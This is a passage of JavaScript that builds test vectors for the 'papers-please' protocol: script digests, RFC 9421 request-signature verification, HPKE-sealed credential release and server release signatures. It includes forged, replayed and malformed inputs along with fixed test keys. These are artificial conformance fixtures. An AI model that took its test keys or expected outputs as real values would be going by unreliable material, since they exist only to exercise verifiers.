    const out = await pp.scriptOutcome(set);
    check(`script-digest ${name}: collected`, !out.refused);
    // Independent composition of the §10.3 formula, as a check on scriptOutcome.
    const parts = [];
    for (const f of set) {
      const b = f.kind === "unreadable" ? 2 : f.size > pp.SCRIPT_CONTENT_LIMIT ? 0 : 1;
      parts.push(lp(f.path), lp(f.real), Uint8Array.of(f.executable ? 4 : 1), u64(f.size), Uint8Array.of(b));
      if (b === 1) parts.push(lp(await sha256(f.content)));
    }
    const manual = await sha256(concat(lp("papers-please-ctx-script-v1"), u32(set.length), ...parts));
    check(`script-digest ${name}: formula composed independently agrees`, hex(manual) === hex(out.digestInput));
    const v = out.facts[0][1];
    if (want.value) check(`script-digest ${name}: fact starts`, v.startsWith(want.value));
    if (want.suffix) check(`script-digest ${name}: fact suffix`, v.endsWith(want.suffix));
    if (!want.suffix) check(`script-digest ${name}: no suffix`, !v.includes("not bound"));
    if (want.files) check(`script-digest ${name}: ${want.files} files`, set.length === want.files);
    check(`script-digest ${name}: one fact, clean ASCII, label ≤ 40, value ≤ 200`, out.facts.length === 1 && out.facts.every(([l, x]) => l.startsWith("script ") && l.length <= 40 && x.length <= 200 && pp.isCleanAscii(l) && pp.isCleanAscii(x)));
    check(`script-digest ${name}: the fact matches the §10.3 grammar`, factRe.test(v));
    const files = [];
    for (const f of set) files.push({ pathHex: hex(f.path), binding: bindingName[pp.scriptBinding(f)], recordHex: hex(await pp.scriptFileBytes(f)) });
    cases.push({ name, program: fileJson(program), argumentFiles: args.map(fileJson), expect: { files, facts: out.facts, digestInput: hex(out.digestInput) } });
  }
  const refusedOut = [];
  for (const [name, program, args, reason] of refusals) {
    const out = await pp.scriptOutcome(pp.scriptSet(program, args));
    check(`script-digest refusal ${name}: refused with "${reason}"`, out.refused === reason);
    refusedOut.push({ name, program: fileJson(program), argumentFiles: args.map(fileJson), reason });
  }
  const main = cases[0];
  const sameSize = cases.find((c) => c.name.startsWith("a script rewritten at the same size"));
  const xbit = cases.find((c) => c.name.startsWith("only the owner-execute bit"));
  check("script-digest: a same-size rewrite changes digestInput", main.expect.digestInput !== sameSize.expect.digestInput && main.argumentFiles[0].size === sameSize.argumentFiles[0].size);
  check("script-digest: the owner-execute bit alone changes digestInput", main.expect.digestInput !== xbit.expect.digestInput);
  check("script-digest: the program fact is the first 12 hex digits of its SHA-256", main.expect.facts[0][1] === `2 files, program ${hex(await sha256(utf8("\x7fELF bash stand-in\n"))).slice(0, 12)}`);
  const L = pp.SCRIPT_CONTENT_LIMIT;
  check("script-digest: the content limit is 256 MiB per file, inclusive; unreadable wins", pp.scriptBinding(Z("/a", L)) === 1 && pp.scriptBinding(Z("/a", L + 1n)) === 0 && pp.scriptBinding(X("/a", L + 1n)) === 2);
  check("script-digest: every binding appears (content, over, unreadable)", ["content", "over", "unreadable"].every((b) => cases.some((c) => c.expect.files.some((f) => f.binding === b))));
  check("script-digest: a size-only argument leaves the script bound by content", cases.filter((c) => c.expect.facts[0][1].includes("not bound")).every((c) => c.expect.files.some((f) => f.binding === "content" && f.pathHex === hex(utf8("/tmp/deploy.sh")))));
  return {
    ...header(
      "PROTOCOL.md §10.3",
      "cases: the program (the resolved argv[0] of §6.3) and the argument files (each argv[1..] element that, taken as a path, absolute or relative to cwd, named an existing regular file after following symbolic links), in argv order, as pp found them: path bytes as used (pathHex is normative), the final target realHex (realpath; empty when it could not be resolved), the stat size (decimal string), the owner-execute bit, kind (file, or unreadable: pp could not resolve, open or read it, or the opened file was not the regular file stat saw, or did not read as exactly size bytes) and, where pp read it, contentHex. The set is the program first, then the argument files unique by path bytes, without the program's own path, sorted by path bytes. Each file has its own binding: unreadable (tag 0x02), else over (tag 0x00) when its size is over 268435456 bytes (256 MiB), else content (tag 0x01 followed by LP(SHA-256(bytes))). Each record is LP(path) ‖ LP(real) ‖ x ‖ U64(size) ‖ tag [‖ LP(SHA-256)], x = 0x04 when the owner-execute bit is set else 0x01. digestInput = SHA-256(LP(domain) ‖ U32(n) ‖ records). The fact is \"<n> file(s), program <first 12 hex of the program's SHA-256>\", plus \" (<k> not bound: <why>)\" when k files are bound by size only, <why> one of \"over 256 MiB\", \"unreadable\", \"over 256 MiB, unreadable\". refusals: the program itself is not bound by content, so the provider is unavailable with the given reason and pp refuses before any request (§10.3, §14.1). The exactly-256-MiB inclusive bound is tested by the client only (a vector would need 256 MiB of content).",
      { domain: pp.SCRIPT_DOMAIN, contentLimit: pp.SCRIPT_CONTENT_LIMIT.toString() },
    ),
    cases,
    refusals: refusedOut,
  };
}

// ---------------------------------------------------------------- signature.json

async function signatureCases(keys) {
  const [k1, k2, k3] = keys;
  const nonce = async (label) => b64url(await labelBytes(`papers-please pp TEST nonce ${label}`, 16));

  async function signRequest({ key, method = "POST", authority = AUTHORITY, path, body, created, nonceValue, components, alg, tag, order, extra }) {
    const cd = await sig.contentDigest(body);
    const params = sig.signatureParams({ created, nonce: nonceValue, keyid: key.deviceId, components, alg, tag, order });
    const base = sig.signatureBase(sig.componentValues({ method, authority, path, contentDigest: cd, extra }), params, components);
    const s = await sig.sign(key.d, base);
    check(`signature over "${path}" verifies with WebCrypto`, await p256.webcryptoVerify(key.publicKey, s, utf8(base)));
    check(`signature over "${path}" is low-S`, p256.isLowS(s));
    return { contentDigest: cd, signatureParams: params, signatureBase: base, signatureInput: `pp=${params}`, signature: `pp=:${b64(s)}:`, sigBytes: s };
  }

  const body1 = JSON.stringify({ approvalId: APPROVAL_ID, waitMs: 25000 });
  const signing = [];
  const s1 = { key: k1, path: BASE_PATH + "approvals/get", body: utf8(body1), created: NOW, nonceValue: await nonce("1") };
  const s2 = { key: k1, authority: "127.0.0.1:8787", path: BASE_PATH + "approvals/get", body: utf8(body1), created: NOW, nonceValue: await nonce("2") };
  const s3 = { key: k2, path: BASE_PATH + "release", body: utf8(JSON.stringify({ approvalId: APPROVAL_ID })), created: NOW - 30, nonceValue: await nonce("3") };
  for (const [name, s] of [
    ["approvals/get on the test authority", s1],
    ["authority with a non-443 port", s2],
    ["second test key", s3],
  ]) {
    const r = await signRequest(s);
    signing.push({
      name,
      key: s.key.id,
      input: { method: "POST", authority: s.authority ?? AUTHORITY, path: s.path, bodyText: new TextDecoder().decode(s.body), created: s.created, nonce: s.nonceValue },
      expect: { contentDigest: r.contentDigest, signatureBase: r.signatureBase, signatureInput: r.signatureInput, signature: r.signature },
    });
  }

  // Verification cases: a request as the server receives it.
  const verification = [];
  const good = await signRequest(s1);
  const req = (over = {}) => ({
    method: "POST",
    authority: AUTHORITY,
    path: s1.path,
    query: null,
    headers: { "content-digest": good.contentDigest, "signature-input": good.signatureInput, signature: good.signature },
    bodyText: body1,
    ...over,
  });
  const STEP = { method_not_allowed: 1, query_not_allowed: 2, missing_header: 3, bad_signature_input: 4, stale: 5, unknown_key: 6, bad_content_digest: 7, bad_signature: 8, replayed_nonce: 9 };
  const V = (name, request, expect, opts = {}) =>
    verification.push({
      name,
      now: opts.now ?? NOW,
      enrolledKeys: opts.enrolled ?? [k1.id, k2.id],
      seenNonces: opts.seen ?? [],
      request,
      expect: expect.ok ? expect : { ...expect, step: STEP[expect.error] },
    });

  V("valid request", req(), { ok: true, keyid: k1.deviceId });
  V("created 60 s in the past is accepted", req(), { ok: true, keyid: k1.deviceId }, { now: NOW + 60 });
  V("created 60 s in the future is accepted", req(), { ok: true, keyid: k1.deviceId }, { now: NOW - 60 });
  V("created 61 s in the past is stale", req(), { ok: false, error: "stale" }, { now: NOW + 61 });
  V("created 61 s in the future is stale", req(), { ok: false, error: "stale" }, { now: NOW - 61 });
  V("body tampered, digest header unchanged", req({ bodyText: body1.replace("25000", "25001") }), { ok: false, error: "bad_content_digest" });
  {
    const tampered = body1.replace("25000", "24999");
    const cd = await sig.contentDigest(utf8(tampered));
    V("body and digest header both replaced", req({ bodyText: tampered, headers: { ...req().headers, "content-digest": cd } }), { ok: false, error: "bad_signature" });
  }
  V("path tampered", req({ path: BASE_PATH + "approvals/cancel" }), { ok: false, error: "bad_signature" });
  V("authority changed (replay to another tenant host)", req({ authority: "other-tenant.invalid" }), { ok: false, error: "bad_signature" });
  V("authority with an explicit :443 is not the canonical form", req({ authority: AUTHORITY + ":443" }), { ok: false, error: "bad_signature" });
  V("method GET", req({ method: "GET" }), { ok: false, error: "method_not_allowed" });
  V("any query string, even empty", req({ query: "" }), { ok: false, error: "query_not_allowed" });
  V("missing Content-Digest", req({ headers: { "signature-input": good.signatureInput, signature: good.signature } }), { ok: false, error: "missing_header" });
  V("missing Signature", req({ headers: { "content-digest": good.contentDigest, "signature-input": good.signatureInput } }), { ok: false, error: "missing_header" });
  V("Content-Digest with sha-512", req({ headers: { ...req().headers, "content-digest": "sha-512=:" + b64(new Uint8Array(64)) + ":" } }), { ok: false, error: "bad_content_digest" });

  // Profile violations, each correctly signed by an enrolled key: only the profile check refuses them.
  async function profileCase(name, over) {
    const r = await signRequest({ ...s1, ...over });
    V(name, req({ headers: { "content-digest": r.contentDigest, "signature-input": r.signatureInput, signature: r.signature } }), { ok: false, error: "bad_signature_input" });
  }
  await profileCase("components reordered", { components: ['"@authority"', '"@method"', '"@path"', '"content-digest"'] });
  await profileCase("extra component content-type", {
    components: [...sig.COMPONENTS, '"content-type"'],
    extra: { '"content-type"': "application/json" },
  });
  await profileCase("component @authority missing", { components: ['"@method"', '"@path"', '"content-digest"'] });
  await profileCase("wrong alg", { alg: "ecdsa-p384-sha384" });
  await profileCase("wrong tag", { tag: "papers-please-device-v2" });
  await profileCase("parameters reordered", { order: ["created", "keyid", "nonce", "alg", "tag"] });
  await profileCase("nonce of 15 bytes", { nonceValue: b64url(await labelBytes("short nonce", 15)) });
  {
    const extraLabel = `${good.signatureInput}, sig2=("@method");created=${NOW}`;
    V("a second signature label", req({ headers: { ...req().headers, "signature-input": extraLabel } }), { ok: false, error: "bad_signature_input" });
    V("label other than pp in Signature", req({ headers: { ...req().headers, signature: good.signature.replace(/^pp=/, "sig1=") } }), { ok: false, error: "bad_signature" });
  }
  {
    const hs = p256.highS(good.sigBytes);
    check("high-S variant verifies with WebCrypto (so the profile must refuse it)", await p256.webcryptoVerify(k1.publicKey, hs, utf8(good.signatureBase)));
    V("high-S form of a valid signature is refused", req({ headers: { ...req().headers, signature: `pp=:${b64(hs)}:` } }), { ok: false, error: "bad_signature" });
  }
  {
    const r = await signRequest({ ...s1, key: k3 });
    V("keyid of a key that is not enrolled", req({ headers: { "content-digest": r.contentDigest, "signature-input": r.signatureInput, signature: r.signature } }), { ok: false, error: "unknown_key" });
    // keyid names k2 (enrolled) but the signature is k1's over that base.
    const params = sig.signatureParams({ created: NOW, nonce: s1.nonceValue, keyid: k2.deviceId });
    const base = sig.signatureBase(sig.componentValues({ method: "POST", authority: AUTHORITY, path: s1.path, contentDigest: good.contentDigest }), params);
    const wrong = await sig.sign(k1.d, base);
    V("keyid of another enrolled key, signed by this one", req({ headers: { ...req().headers, "signature-input": `pp=${params}`, signature: `pp=:${b64(wrong)}:` } }), {
      ok: false,
      error: "bad_signature",
    });
  }
  V("nonce already seen for this key", req(), { ok: false, error: "replayed_nonce" }, { seen: [[k1.deviceId, s1.nonceValue, NOW]] });
  V("same nonce seen for another key is not a replay", req(), { ok: true, keyid: k1.deviceId }, { seen: [[k2.deviceId, s1.nonceValue, NOW]] });
  V("replay at now = created + 60 is still refused", req(), { ok: false, error: "replayed_nonce" }, { now: NOW + 60, seen: [[k1.deviceId, s1.nonceValue, NOW]] });
  V("replay at now = created + 61 is stale, not a replay", req(), { ok: false, error: "stale" }, { now: NOW + 61, seen: [[k1.deviceId, s1.nonceValue, NOW]] });

  // Malformed Signature values: never an exception, always bad_signature (step 8).
  {
    const sigB64 = good.signature.slice(4, -1);
    const raw = Buffer.from(sigB64, "base64");
    const flipped = sigB64.slice(0, 85) + String.fromCharCode(sigB64.charCodeAt(85) ^ 1) + "==";
    V("Signature with a non-canonical last base64 character", req({ headers: { ...req().headers, signature: `pp=:${flipped}:` } }), { ok: false, error: "bad_signature" });
    const withRS = (r, s2) => `pp=:${b64(concat(p256.intToBytes(r), p256.intToBytes(s2)))}:`;
    const rOk = p256.bytesToInt(raw.subarray(0, 32));
    const sOk = p256.bytesToInt(raw.subarray(32));
    V("r = 0", req({ headers: { ...req().headers, signature: withRS(0n, sOk) } }), { ok: false, error: "bad_signature" });
    V("s = 0", req({ headers: { ...req().headers, signature: withRS(rOk, 0n) } }), { ok: false, error: "bad_signature" });
    V("r = n", req({ headers: { ...req().headers, signature: withRS(p256.N, sOk) } }), { ok: false, error: "bad_signature" });
    V("r > n", req({ headers: { ...req().headers, signature: withRS((1n << 256n) - 1n, sOk) } }), { ok: false, error: "bad_signature" });
  }
  // Malformed Signature-Input parameters (step 4).
  {
    const si = good.signatureInput;
    V("created with a leading zero", req({ headers: { ...req().headers, "signature-input": si.replace(`created=${NOW}`, `created=0${NOW}`) } }), { ok: false, error: "bad_signature_input" });
    V("created with 16 digits", req({ headers: { ...req().headers, "signature-input": si.replace(`created=${NOW}`, `created=${"1".repeat(16)}`) } }), { ok: false, error: "bad_signature_input" });
    const lastSwap = (v, alt) => v.slice(0, -1) + alt;
    const n2 = lastSwap(s1.nonceValue, s1.nonceValue.endsWith("B") ? "C" : "B");
    V("nonce with a non-canonical last character", req({ headers: { ...req().headers, "signature-input": si.replace(s1.nonceValue, n2) } }), { ok: false, error: "bad_signature_input" });
    const kid2 = lastSwap(k1.deviceId, k1.deviceId.endsWith("B") ? "C" : "B");
    V("keyid with a non-canonical last character", req({ headers: { ...req().headers, "signature-input": si.replace(k1.deviceId, kid2) } }), { ok: false, error: "bad_signature_input" });
    V("Signature-Input sent twice and joined with a comma", req({ headers: { ...req().headers, "signature-input": `${si}, ${si}` } }), { ok: false, error: "bad_signature_input" });
  }

  // Run the JS verifier over every case.
  for (const c of verification) {
    const keysById = Object.fromEntries(keys.map((k) => [k.id, k]));
    const lookup = (kid) => {
      for (const id of c.enrolledKeys) if (keysById[id].deviceId === kid) return keysById[id].publicKey;
      return null;
    };
    // A nonce is retained until now > its created + 60.
    const seen = (kid, n) => c.seenNonces.some(([a, b, created]) => a === kid && b === n && c.now <= created + sig.WINDOW_SECONDS);
    let r;
    try {
      r = await sig.verify({ ...c.request, body: utf8(c.request.bodyText) }, c.now, lookup, seen);
    } catch (e) {
      r = { ok: false, error: `threw: ${e.message}` };
    }
    const got = r.ok ? { ok: true, keyid: r.keyid } : { ok: false, error: r.error, step: STEP[r.error] };
    check(`signature verification "${c.name}" gives ${JSON.stringify(c.expect)}`, JSON.stringify(got) === JSON.stringify(c.expect));
  }
  return {
    ...header(
      "PROTOCOL.md §9",
      "RFC 9421 profile. signing: request to Content-Digest, signature base, Signature-Input and Signature (RFC 6979 deterministic nonce, then low-S, so a deterministic signer reproduces the bytes; a randomised signer must instead verify). verification: a request as received, the clock (integer seconds), the enrolled test keys and the nonces already recorded as [keyid, nonce, created], to { ok, keyid } or { ok: false, error, step } (step = the §9.3 check that refuses). A recorded nonce is retained until now > created + 60. Header names are lower-case.",
      {
        authority: AUTHORITY,
        windowSeconds: sig.WINDOW_SECONDS,
        nonceRetention: "until now > created + 60",
        errorCodesInCheckOrder: [
          "method_not_allowed",
          "query_not_allowed",
          "missing_header",
          "bad_signature_input",
          "stale",
          "unknown_key",
          "bad_content_digest",
          "bad_signature",
          "replayed_nonce",
        ],
        keys: keys.map(keyJson),
      },
    ),
    signing,
    verification,
  };
}

// ---------------------------------------------------------------- hpke-rfc9180-a3.json

function hpkeA3() {
  return {
    ...header(
      "PROTOCOL.md §11; RFC 9180 Appendix A.3.1",
      "The DHKEM(P-256, HKDF-SHA256) / HKDF-SHA256 / AES-128-GCM mode_base entry of the CFRG test vectors, unchanged (hex). A single-shot open uses sequence 0 only.",
      { source: A3_SOURCE },
    ),
    vector: A3,
  };
}

// ---------------------------------------------------------------- hpke-release.json

async function hpkeRelease(keys, rcpt, scenario, server) {
  const k1 = keys[0];
  const approvalId = APPROVAL_ID;
  const requestDigest = scenario.requestDigest;
  const info = pp.releaseInfo(k1.deviceId, approvalId, requestDigest);
  const env = scenario.env;
  const plaintexts = {
    CLOUDFLARE_API_TOKEN: "TEST-VALUE-not-a-real-token-0123456789",
    CLOUDFLARE_ACCOUNT_ID: "TEST-account-0000000000000000",
  };
  const values = [];
  for (const m of env) {
    const ikmE = await labelBytes(`papers-please pp TEST HPKE ikmE ${m.name}`);
    const aad = pp.valueAad(m);
    const pt = utf8(plaintexts[m.name]);
    const { enc, ct } = await hpke.sealBase(rcpt.pk, info, aad, pt, ikmE);
    const back = await hpke.openBase(rcpt.sk, enc, info, aad, ct);
    check(`hpke-release ${m.name}: open round-trips`, hex(back) === hex(pt));
    values.push({ mapping: m, ikmE: hex(ikmE), aadHex: hex(aad), plaintextText: plaintexts[m.name], plaintextHex: hex(pt), encHex: hex(enc), ctHex: hex(ct), enc: b64url(enc), ct: b64url(ct) });
  }
  const [va, vb] = values;
  const otherR = await hpke.deriveKeyPair(await labelBytes("papers-please pp TEST HPKE other recipient ikmR"));
  const wrongInfo = pp.releaseInfo(k1.deviceId, APPROVAL_ID_2, requestDigest);
  const wrongInfoDevice = pp.releaseInfo(keys[1].deviceId, approvalId, requestDigest);
  const wrongInfoDigest = pp.releaseInfo(k1.deviceId, approvalId, "0".repeat(64));
  const aadOtherRef = pp.valueAad({ ...va.mapping, ref: "cf-staging" });
  const aadOtherField = pp.valueAad({ ...va.mapping, field: "credential-2" });
  const versioned = { ...va.mapping, version: "3" };
  const aadVersion = pp.valueAad(versioned);
  const sealedV = await hpke.sealBase(rcpt.pk, info, aadVersion, utf8(va.plaintextText), await labelBytes("papers-please pp TEST HPKE ikmE versioned"));
  const flip = (h) => {
    const b = fromHex(h);
    b[b.length - 1] ^= 1;
    return hex(b);
  };
  const opens = [
    { name: "value A opens", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: true, plaintextHex: va.plaintextHex } },
    { name: "value B opens", skR: "recipient", infoHex: hex(info), aadHex: vb.aadHex, encHex: vb.encHex, ctHex: vb.ctHex, expect: { ok: true, plaintextHex: vb.plaintextHex } },
    { name: "wrong aad (B's aad on A's ciphertext)", skR: "recipient", infoHex: hex(info), aadHex: vb.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "wrong info (another approvalId)", skR: "recipient", infoHex: hex(wrongInfo), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "wrong recipient key", skR: "other", infoHex: hex(info), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "last tag bit flipped", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: va.encHex, ctHex: flip(va.ctHex), expect: { ok: false } },
    { name: "ciphertext shorter than the tag", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex.slice(0, 30), expect: { ok: false } },
    { name: "enc not on the curve", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: "04" + "00".repeat(64), ctHex: va.ctHex, expect: { ok: false } },
    { name: "wrong info (another deviceId)", skR: "recipient", infoHex: hex(wrongInfoDevice), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "wrong info (another requestDigest)", skR: "recipient", infoHex: hex(wrongInfoDigest), aadHex: va.aadHex, encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "aad differing only in ref (same name)", skR: "recipient", infoHex: hex(info), aadHex: hex(aadOtherRef), encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "aad differing only in field (same name)", skR: "recipient", infoHex: hex(info), aadHex: hex(aadOtherField), encHex: va.encHex, ctHex: va.ctHex, expect: { ok: false } },
    { name: "aad with a version opens with that aad", skR: "recipient", infoHex: hex(info), aadHex: hex(aadVersion), encHex: hex(sealedV.enc), ctHex: hex(sealedV.ct), expect: { ok: true, plaintextHex: va.plaintextHex } },
    { name: "a version-sealed value does not open without the version", skR: "recipient", infoHex: hex(info), aadHex: va.aadHex, encHex: hex(sealedV.enc), ctHex: hex(sealedV.ct), expect: { ok: false } },
  ];
  check("hpke-release: the version aad ends with OPT(version) ‖ LP(field)", hex(aadVersion).endsWith(hex(concat(opt("3"), lp(va.mapping.field)))));
  for (const o of opens) {
    const sk = o.skR === "recipient" ? rcpt.sk : otherR.sk;
    let got;
    try {
      got = { ok: true, plaintextHex: hex(await hpke.openBase(sk, fromHex(o.encHex), fromHex(o.infoHex), fromHex(o.aadHex), fromHex(o.ctHex))) };
    } catch {
      got = { ok: false };
    }
    check(`hpke-release open "${o.name}"`, JSON.stringify(got) === JSON.stringify(o.expect));
  }

  // Whole-response checks (PROTOCOL.md §11.4).
  async function sealFor(m, text, label) {
    const ikmE = await labelBytes(`papers-please pp TEST HPKE ikmE ${label}`);
    const { enc, ct } = await hpke.sealBase(rcpt.pk, info, pp.valueAad(m), typeof text === "string" ? utf8(text) : text, ikmE);
    return { name: m.name, enc: b64url(enc), ct: b64url(ct) };
  }
  const A = { name: va.mapping.name, enc: va.enc, ct: va.ct };
  const B = { name: vb.mapping.name, enc: vb.enc, ct: vb.ct };
  const responses = [
    ["both values, in mapping order", [A, B], { ok: true, names: [A.name, B.name].sort() }],
    ["both values, reversed order", [B, A], { ok: true, names: [A.name, B.name].sort() }],
    ["missing a name", [A], { ok: false, code: "name_set_mismatch" }],
    ["an extra name", [A, B, { ...A, name: "EXTRA" }], { ok: false, code: "name_set_mismatch" }],
    ["a duplicate name", [A, B, A], { ok: false, code: "duplicate_name" }],
    ["values swapped between names", [{ ...A, name: B.name }, { ...B, name: A.name }], { ok: false, code: "open_failed" }],
    ["enc that is not base64url", [{ ...A, enc: A.enc + "=" }, B], { ok: false, code: "open_failed" }],
    ["a value of 7 bytes (ct is 23 bytes: refused by size before opening)", [await sealFor(va.mapping, "1234567", "short"), B], { ok: false, code: "open_failed" }],
    ["a value of exactly 8 bytes", [await sealFor(va.mapping, "12345678", "eight"), B], { ok: true, names: [A.name, B.name].sort() }],
    ["a value containing NUL", [await sealFor(va.mapping, "abcd\u0000efgh", "nul"), B], { ok: false, code: "contains_nul" }],
    ["a value of 32768 bytes", [await sealFor(va.mapping, "v".repeat(32768), "max"), B], { ok: true, names: [A.name, B.name].sort() }],
    ["a value of 32769 bytes (ct is 32 785 bytes: refused by size before opening)", [await sealFor(va.mapping, "v".repeat(32769), "toolong"), B], { ok: false, code: "open_failed" }],
    ["enc of 64 bytes", [{ ...A, enc: b64url(fromB64url(A.enc).subarray(0, 64)) }, B], { ok: false, code: "open_failed" }],
    ["enc of 66 bytes", [{ ...A, enc: b64url(concat(fromB64url(A.enc), Uint8Array.of(0))) }, B], { ok: false, code: "open_failed" }],
    ["ct of 23 bytes", [{ ...A, ct: b64url(fromB64url(A.ct).subarray(0, 23)) }, B], { ok: false, code: "open_failed" }],
    ["ct of 24 bytes (8-byte minimum plus tag, but forged)", [{ ...A, ct: b64url(fromB64url(A.ct).subarray(0, 24)) }, B], { ok: false, code: "open_failed" }],
  ];
  const responseCases = [];
  // Every response is signed by the server key over the values it carries (§11.5), so each case
  // reaches the check it is about; a response whose values do not decode carries the genuine
  // signature (it is refused by size or encoding, check 3, before the signature is looked at).
  const genuine = await signRelease(server, info, [A, B]);
  for (const [name, vals, expect] of responses) {
    const signed = decodeValues(vals) ? await signRelease(server, info, vals) : genuine;
    opensAttempted = 0;
    const got = await checkRelease(env, vals, rcpt.sk, info, server.publicKey, signed.serverSignature);
    if (/^(enc of|ct of 23|a value of 32769|a value of 7 bytes)/.test(name)) check(`hpke-release response "${name}": refused before any open`, opensAttempted === 0);
    check(`hpke-release response "${name}" gives ${JSON.stringify(expect)}`, JSON.stringify(got) === JSON.stringify(expect));
    responseCases.push({ name, values: vals, serverSignature: signed.serverSignature, signedMessageHex: hex(signed.message), expect });
  }
  return {
    ...header(
      "PROTOCOL.md §11",
      "Release encryption for the main scenario: info and aad bytes, one single-shot HPKE seal per value with a derived ephemeral key (ikmE, RFC 9180 §7.1.3 DeriveKeyPair, as the RFC's own vectors do; real senders use a random ephemeral key), single opens that must fail, and whole-response checks. Every response carries serverSignature, the test server key's signature (§11.5) over signedMessageHex; the signature-specific cases are in release-signature.json.",
      {
        suite: { mode: 0, kem_id: hpke.KEM_ID, kdf_id: hpke.KDF_ID, aead_id: hpke.AEAD_ID },
        recipient: { label: TEST_KEY_LABEL, ikmR: hex(rcpt.ikmR), skR: hex(rcpt.skBytes), pkR: hex(rcpt.pk), pkRBase64url: b64url(rcpt.pk) },
        otherRecipient: { label: TEST_KEY_LABEL, skR: hex(otherR.skBytes), pkR: hex(otherR.pk) },
        deviceId: k1.deviceId,
        approvalId,
        requestDigest,
        infoHex: hex(info),
        releaseCodesInCheckOrder: ["duplicate_name", "name_set_mismatch", "open_failed", "bad_server_signature", "open_failed", "too_short", "too_long", "contains_nul"],
        serverKey: { id: server.id, publicKey: hex(server.publicKey), serverKeyId: server.serverKeyId, see: "release-signature.json" },
        sizeLimits: { enc: 65, ctMin: 24, ctMax: 32784 },
      },
    ),
    mapping: env,
    values,
    opens,
    responses: responseCases,
  };
}

let opensAttempted = 0;

// ---------------------------------------------------------------- release-signature.json

async function releaseSignatureCases(keys, rcpt, scenario, server, otherServer, release) {
  const k1 = keys[0];
  const env = scenario.env;
  const info = pp.releaseInfo(k1.deviceId, release.approvalId, scenario.requestDigest);
  const [va, vb] = release.values;
  const A = { name: va.mapping.name, enc: va.enc, ct: va.ct };
  const B = { name: vb.mapping.name, enc: vb.enc, ct: vb.ct };
  check("release-signature: response order differs from name order", pp.byNameBytes(A, B) > 0);
  const genuine = await signRelease(server, info, [A, B]);
  const message = genuine.message;
  const sigBytes = genuine.sigBytes;
  const otherS = p256.highS(sigBytes);
  const sIsLow = p256.isLowS(sigBytes);
  const n = p256.intToBytes(p256.N);
  const zero = new Uint8Array(32);
  const flipped = (b, at) => {
    const c = Uint8Array.from(b);
    c[at] ^= 1;
    return c;
  };
  // The message bytes, composed here independently of pp.releaseSignatureMessage.
  const sorted = [B, A];
  const composed = concat(
    lp("papers-please-pp-release-sig-v1"),
    lp(info),
    u32(2),
    ...sorted.flatMap((v) => [lp(v.name), lp(fromB64url(v.enc)), lp(fromB64url(v.ct))]),
  );
  check("release-signature: the message composed independently agrees with the library", hex(composed) === hex(message));
  const responseOrderMessage = concat(lp(pp.RELEASE_SIG_DOMAIN), lp(info), u32(2), ...[A, B].flatMap((v) => [lp(v.name), lp(fromB64url(v.enc)), lp(fromB64url(v.ct))]));
  const otherInfo = pp.releaseInfo(k1.deviceId, APPROVAL_ID_2, scenario.requestDigest);
  // n = 0 (review R2-7): well defined (no value parts after U32(0)) and pinned for the server's
  // encoder; a client never accepts it, because every mapping has 1 to 25 names (check 2).
  const empty = await signRelease(server, info, []);
  check("release-signature: the empty message is LP(domain) ‖ LP(info) ‖ U32(0)", hex(empty.message) === hex(concat(lp(pp.RELEASE_SIG_DOMAIN), lp(info), u32(0))));

  // Byte-level verification (pp-sign's verify_server_signature).
  const signatures = [
    ["the server's signature (S as computed)", server.publicKey, message, sigBytes, true],
    ["the same signature in the other S form", server.publicKey, message, otherS, true],
    ["another server key", otherServer.publicKey, message, sigBytes, false],
    ["a device key (test-key-1)", k1.publicKey, message, sigBytes, false],
    ["one bit of the message flipped", server.publicKey, flipped(message, message.length - 1), sigBytes, false],
    ["the message with another approval's info", server.publicKey, pp.releaseSignatureMessage(otherInfo, decodeValues([A, B])), sigBytes, false],
    ["the message with the values in response order", server.publicKey, responseOrderMessage, sigBytes, false],
    ["one bit of r flipped", server.publicKey, message, flipped(sigBytes, 5), false],
    ["one bit of s flipped", server.publicKey, message, flipped(sigBytes, 40), false],
    ["r = 0", server.publicKey, message, concat(zero, sigBytes.subarray(32)), false],
    ["s = 0", server.publicKey, message, concat(sigBytes.subarray(0, 32), zero), false],
    ["r = n", server.publicKey, message, concat(n, sigBytes.subarray(32)), false],
    ["s = n", server.publicKey, message, concat(sigBytes.subarray(0, 32), n), false],
    ["63 bytes", server.publicKey, message, sigBytes.subarray(0, 63), false],
    ["65 bytes", server.publicKey, message, concat(sigBytes, Uint8Array.of(0)), false],
    ["empty", server.publicKey, message, new Uint8Array(0), false],
    ["an empty value set (n = 0), signed", server.publicKey, empty.message, empty.sigBytes, true],
  ].map(([name, pub, msg, sg, valid]) => ({ name, publicKey: hex(pub), messageHex: hex(msg), signatureHex: hex(sg), valid }));
  for (const c of signatures) {
    const got = await clientVerifiesServerSignature(fromHex(c.publicKey), fromHex(c.messageHex), b64url(fromHex(c.signatureHex)));
    check(`release-signature "${c.name}" verdict`, got === c.valid);
  }

  // Text-level: serverSignature as the response carries it, against the genuine message.
  const text = genuine.serverSignature;
  const lastChar = text[text.length - 1];
  const alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
  // 64 bytes leave 4 unused bits in the last character; setting one makes it non-canonical.
  const nonCanonical = text.slice(0, -1) + alphabet[alphabet.indexOf(lastChar) | 1];
  const encodings = [
    ["canonical base64url of 64 bytes", text, true],
    ["the other S form", b64url(otherS), true],
    ["padded", text + "==", false],
    ["85 characters", text.slice(0, 85), false],
    ["87 characters", text + "A", false],
    ["non-canonical trailing bits", nonCanonical, false],
    ["standard base64 alphabet character", "+" + text.slice(1), false],
    ["empty string", "", false],
    ["absent (null)", null, false],
  ].map(([name, serverSignature, valid]) => ({ name, serverSignature, valid }));
  for (const c of encodings) {
